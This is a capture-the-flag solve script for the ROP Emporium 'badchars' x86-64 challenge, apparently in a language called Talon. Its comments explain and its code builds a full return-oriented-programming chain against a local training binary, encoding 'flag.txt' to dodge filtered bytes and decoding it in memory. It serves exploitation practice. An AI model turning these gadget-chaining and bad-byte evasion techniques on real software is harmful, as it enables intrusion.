# badchars (ROP Emporium, x86-64) solved in Talon.
#
# The program filters four bytes out of everything it reads: 'x', 'g', 'a' and
# '.'. A matched byte is overwritten with 0xeb before the buffer is used, so
# "flag.txt" cannot simply be written into memory: every 'g', 'a' and '.' in it
# would come back as 0xeb.
#
# The way round it is a two-step:
#
#   - store an encoded "flag.txt" in .bss with mov qword ptr [r13], r12; ret,
#     where each byte has `key` added to it, so no byte is one of the four;
#   - decode it in place one byte at a time with sub byte ptr [r15], r14b; ret,
#     which subtracts the key from the byte at [r15].
#
# Nothing in the chain itself contains a filtered byte either: the gadget
# addresses, the encoded word and the key all avoid 'x', 'g', 'a' and '.'.
#
# Run from the repository root on Linux:
#   talon run examples/ctf/badchars/solve.talon

let elf = Elf("./examples/ctf/badchars/badchars")
let gadgets = ROP("./examples/ctf/badchars/badchars")

let pop_rdi = gadgets.find_gadget("pop rdi; ret")
let pop_r12_to_r15 = gadgets.find_gadget("pop r12; pop r13; pop r14; pop r15; ret")
let pop_r15 = gadgets.find_gadget("pop r15; ret")
let write_qword = gadgets.find_gadget("mov qword ptr [r13], r12; ret")
let sub_byte = gadgets.find_gadget("sub byte ptr [r15], r14b; ret")

# Where the path is built: the binary's own .bss, not a guessed constant.
let target = elf.bss()
let path = "flag.txt"
let key = 32

# "flag.txt" as one 64-bit word, low byte first, every byte shifted by the key.
let chunk = 0
for i in 0..len(path)
    chunk = chunk + ((ord(path[i]) + key) << (i * 8))
end

# r14 holds the key from here on, so only r15 has to be reset per byte.
let payload = cyclic(40)
payload = payload + p64(pop_r12_to_r15) + p64(chunk) + p64(target) + p64(key) + p64(target)
payload = payload + p64(write_qword)
payload = payload + p64(sub_byte)
for i in 1..8
    payload = payload + p64(pop_r15) + p64(target + i) + p64(sub_byte)
end
payload = payload + p64(pop_rdi) + p64(target) + p64(elf.plt["print_file"])

let p = process("./badchars", cwd: "./examples/ctf/badchars")
recvuntil(p, b"> ")
sendline(p, payload)
print(str(recvuntil(p, b"}")))
